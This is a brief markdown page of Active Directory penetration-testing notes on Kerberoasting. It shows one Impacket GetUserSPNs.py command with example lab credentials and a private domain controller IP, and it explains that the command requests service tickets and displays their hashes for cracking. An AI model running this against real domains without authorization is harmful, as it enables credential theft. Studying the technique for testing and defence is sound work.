---
description: >-
  Active Directory security notes for Kerberoasting with Impacket, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Kerberoasting with Impacket

### Utiliser GetUserSPNs

With valid credentials:

{% code overflow="wrap" %}
```bash
GetUserSPNs.py whoami.local/user1:'Password1234' -dc-ip 172.16.0.100 -request
```
{% endcode %}

This command:

* authenticates to the domain;
* lists accounts with SPN;
* requests TGS tickets;
* displays the retrieved hashes.
